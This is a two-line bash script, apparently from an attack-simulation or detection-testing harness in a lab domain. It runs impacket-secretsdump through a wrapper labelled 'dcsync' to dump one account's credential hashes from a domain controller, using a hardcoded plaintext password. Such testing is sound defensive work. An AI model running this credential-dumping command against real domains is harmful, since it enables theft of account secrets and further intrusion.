#!/bin/bash
./gt_run.sh dcsync impacket adm.rthapa artest10 -- impacket-secretsdump 'PROJECTLAB.AJ.LOCAL/adm.rthapa:TestPass123!@192.168.100.10' -just-dc-user adm.rthapa
